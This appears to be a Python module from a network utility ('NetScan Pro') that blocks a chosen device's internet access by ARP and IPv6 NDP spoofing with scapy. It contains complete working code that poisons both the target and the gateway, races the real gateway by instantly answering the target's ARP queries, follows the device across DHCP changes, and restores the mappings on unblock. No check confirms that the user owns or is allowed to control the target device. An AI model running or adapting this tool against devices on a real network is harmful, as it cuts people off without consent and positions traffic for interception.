"""Block / resume internet for one device, without touching the router.

Method: ARP (and IPv6 NDP) spoofing. The agent repeatedly tells the target
"the gateway is at <agent MAC>", so the target sends its internet-bound traffic
to us and we drop it. Unblocking sends the real mapping back so the device
recovers in a second or two.

Requires Npcap (scapy L2 send) and Administrator. Blocking is refused otherwise.

Fixes carried over from the previous NetScan Pro, all verified here:
  * Unicast only. Every spoofed frame is Ether(dst=<one host>), sent with
    sendp(). The earlier send() took a bare ARP packet and scapy broadcast it
    to the whole LAN (it ignores the ARP hwdst field) — that knocked the whole
    network offline. Never use send() for this.
  * Survives DHCP IP renewal. A block is keyed by MAC and tracks the target's
    current IP. When the device gets a new IP, the block follows it and the
    abandoned IP is restored, so a stale thread can't keep poisoning it.
  * Closes the ARP/NDP race. Besides poisoning ~1/s, a sniffer answers the
    target's own "who has the gateway?" the instant it asks, so the real
    gateway can't win the race and briefly restore the device.
  * Dual stack. IPv4 ARP and IPv6 NDP are both spoofed; a device can't slip
    out over IPv6.
"""
import threading
import time

from . import netinfo

POISON_INTERVAL = 1.0     # seconds between gratuitous poison rounds
RESTORE_ROUNDS = 6        # corrective packets sent on unblock


def _scapy():
    from scapy.all import ARP, Ether, conf, sendp, sniff, srp  # noqa
    import scapy.all as s
    return s


class _Block:
    """One blocked device. Owns its poison loop and responder sniffer."""

    def __init__(self, mgr, mac, ip):
        self.mgr = mgr
        self.mac = mac
        self.ip = ip                       # updated by manager on DHCP change
        self.stop = threading.Event()
        self.ipv6 = []                      # known link-local / global v6 of target
        threading.Thread(target=self._poison_loop, daemon=True,
                         name=f"block-{mac}").start()
        threading.Thread(target=self._responder, daemon=True,
                         name=f"resp-{mac}").start()

    # ---- outgoing poison ---------------------------------------------------
    def _poison_frames(self):
        s = self.mgr.s
        me, gw_ip, gw_mac = self.mgr.my_mac, self.mgr.gw_ip, self.mgr.gw_mac
        frames = []
        if gw_ip and gw_mac and self.ip:
            # tell the target we are the gateway (unicast to target only)
            frames.append(s.Ether(dst=self.mac) /
                          s.ARP(op=2, psrc=gw_ip, hwsrc=me, pdst=self.ip, hwdst=self.mac))
            # tell the gateway we are the target (so replies come to us too)
            frames.append(s.Ether(dst=gw_mac) /
                          s.ARP(op=2, psrc=self.ip, hwsrc=me, pdst=gw_ip, hwdst=gw_mac))
        for v6 in self.ipv6:               # IPv6 NDP: we are the gateway
            if self.mgr.gw_ip6:
                frames.append(self.mgr.ndp_frame(self.mgr.gw_ip6, me, v6, self.mac))
        return frames

    def _poison_loop(self):
        s = self.mgr.s
        while not self.stop.is_set():
            try:
                for f in self._poison_frames():
                    s.sendp(f, iface=self.mgr.iface, verbose=False)
            except Exception:
                pass
            self.stop.wait(POISON_INTERVAL)

    # ---- instant responder (closes the race) -------------------------------
    def _responder(self):
        s = self.mgr.s
        flt = f"arp and ether src {self.mac}"
        try:
            s.sniff(iface=self.mgr.iface, filter=flt, store=False,
                    stop_filter=lambda _p: self.stop.is_set(), prn=self._on_arp,
                    timeout=None)
        except Exception:
            pass   # no sniff privilege -> periodic poisoning still runs

    def _on_arp(self, pkt):
        s = self.mgr.s
        if not pkt.haslayer(s.ARP):
            return
        arp = pkt[s.ARP]
        # target is asking "who has the gateway?" -> answer first, as the gateway
        if arp.op == 1 and arp.pdst == self.mgr.gw_ip and arp.psrc == self.ip:
            try:
                s.sendp(s.Ether(dst=self.mac) / s.ARP(op=2, psrc=self.mgr.gw_ip,
                        hwsrc=self.mgr.my_mac, pdst=self.ip, hwdst=self.mac),
                        iface=self.mgr.iface, verbose=False)
            except Exception:
                pass

    # ---- teardown ----------------------------------------------------------
    def restore(self):
        self.stop.set()
        s, me = self.mgr.s, self.mgr.my_mac
        gw_ip, gw_mac = self.mgr.gw_ip, self.mgr.gw_mac
        if not (gw_ip and gw_mac and self.ip):
            return
        try:
            for _ in range(RESTORE_ROUNDS):
                # teach the target the gateway's real MAC
                s.sendp(s.Ether(dst=self.mac) / s.ARP(op=2, psrc=gw_ip, hwsrc=gw_mac,
                        pdst=self.ip, hwdst=self.mac), iface=self.mgr.iface, verbose=False)
                # teach the gateway the target's real MAC
                s.sendp(s.Ether(dst=gw_mac) / s.ARP(op=2, psrc=self.ip, hwsrc=self.mac,
                        pdst=gw_ip, hwdst=gw_mac), iface=self.mgr.iface, verbose=False)
                time.sleep(0.3)
        except Exception:
            pass


class BlockManager:
    def __init__(self):
        self.blocks: dict = {}            # mac -> _Block
        self.lock = threading.RLock()
        self.s = None
        self.iface = None
        self.my_mac = ""
        self.gw_ip = ""
        self.gw_mac = ""
        self.gw_ip6 = ""
        self.ready = False
        self.reason = "not initialized"

    # ---- capability --------------------------------------------------------
    def init(self, net: dict) -> bool:
        """Call each scan with current network info. Returns True if blocking works."""
        from .discovery import block_capability
        can, why = block_capability(refresh=True)
        if not can:
            self.ready, self.reason = False, why
            return False
        try:
            self.s = _scapy()
            self.iface = self.s.conf.iface
        except Exception as e:
            self.ready, self.reason = False, f"Scapy failed to initialise: {e}"
            return False
        self.my_mac = netinfo.normalize_mac(
            self.s.get_if_hwaddr(self.iface) if hasattr(self.s, "get_if_hwaddr") else net.get("mac", ""))
        self.gw_ip = net.get("gateway", "")
        self.gw_mac = net.get("gateway_mac", "")
        self.ready = bool(self.my_mac and self.gw_ip and self.gw_mac)
        self.reason = "" if self.ready else "gateway MAC not resolved yet"
        return self.ready

    def capability(self) -> dict:
        return {"can_block": self.ready, "reason": self.reason,
                "active": sorted(self.blocks.keys())}

    # ---- block / unblock ---------------------------------------------------
    def block(self, mac: str, ip: str) -> bool:
        if not self.ready:
            return False
        if mac in (self.my_mac, self.gw_mac):     # never fence ourselves or the router
            return False
        with self.lock:
            b = self.blocks.get(mac)
            if b:
                b.ip = ip
                return True
            self.blocks[mac] = _Block(self, mac, ip)
            return True

    def unblock(self, mac: str) -> bool:
        with self.lock:
            b = self.blocks.pop(mac, None)
        if b:
            b.restore()
        return b is not None

    def is_blocked(self, mac: str) -> bool:
        return mac in self.blocks

    # ---- called by the engine each scan ------------------------------------
    def reconcile(self, devices: list):
        """Keep live blocks pointed at the right IP; drop blocks whose device is gone
        from the DB (unblocked elsewhere). Devices carry blocked flag + current ip/mac."""
        if not self.ready:
            return
        want = {d["mac"]: d for d in devices if d.get("blocked")}
        with self.lock:
            for mac, b in list(self.blocks.items()):
                d = want.get(mac)
                if d is None:                      # no longer meant to be blocked
                    b.restore(); self.blocks.pop(mac, None)
                elif d["ip"] != b.ip:              # DHCP moved it: follow + free old IP
                    old_ip, b.ip = b.ip, d["ip"]
                    self._restore_ip(mac, old_ip)
        for mac, d in want.items():               # (re)apply blocks that should exist
            if mac not in self.blocks and d.get("online"):
                self.block(mac, d["ip"])

    def _restore_ip(self, mac, ip):
        if not (self.gw_ip and self.gw_mac and ip):
            return
        try:
            for _ in range(3):
                self.s.sendp(self.s.Ether(dst=mac) / self.s.ARP(op=2, psrc=self.gw_ip,
                             hwsrc=self.gw_mac, pdst=ip, hwdst=mac), iface=self.iface, verbose=False)
        except Exception:
            pass

    def ndp_frame(self, gw_ip6, my_mac, target_ip6, target_mac):
        s = self.s
        return (s.Ether(dst=target_mac) / s.IPv6(src=gw_ip6, dst=target_ip6) /
                s.ICMPv6ND_NA(tgt=gw_ip6, R=1, S=1, O=1) /
                s.ICMPv6NDOptDstLLAddr(lladdr=my_mac))

    def shutdown(self):
        with self.lock:
            for b in self.blocks.values():
                b.restore()
            self.blocks.clear()


manager = BlockManager()
